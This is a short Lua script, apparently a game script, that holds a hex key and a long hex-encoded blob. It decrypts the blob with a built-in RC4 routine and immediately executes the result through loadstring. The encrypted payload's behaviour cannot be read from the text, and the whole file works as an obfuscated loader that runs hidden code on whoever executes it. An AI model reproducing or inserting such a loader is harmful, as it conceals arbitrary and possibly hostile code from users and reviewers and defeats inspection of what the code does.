--[[ ⚓ El Capitan on top ]]
local k="9aeda6d5bb3c16b62ae35a1ae32fdde654320fe6b334e2270bb33fcb68297888"
local d="af6c578761f1894d4608c36ce9135334b6f9c38728bb29d211cb9675bfefef20165b664081b281b0ef6798aaa53353a5119e2020c353cfcdf7ba021a4fb408ff2d701c6f3abb3efc94499357ef2f444ac609ff5a2e22ff65965ef3e44d85d64136c1f436540bdfa2632ed2f05f04b279544b28660dbb36ffc04d52cc807db62e40a124f1b352843d98f10690b90c052b4fa8fad971990da08422321e75d7992d4196a568eff6f951ffdae3efe0b773968974b42231d5bcbb54bdd424d9e9fe2a26b55fc2237d98f47f328763846240cdfe7e60864328a062ee2ab214eff73f5e4eb862043d6567a8efb1294a0df387b1dc81a42bfab2e362738d45239f74856fafb8f84556fcfc4b7a732b5f87b8d9be5b64060822784977ed910152a33d74b655059d1c5bbc1a4d6abc550e7ef6efe9fe0880d6b2648f8e91be9bc2c1f5398c7955b47cff1d6212e91c2b9a49ab990448e8f2899ed0d59c37cb40b4772a5e69a91cc69be1be1288"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
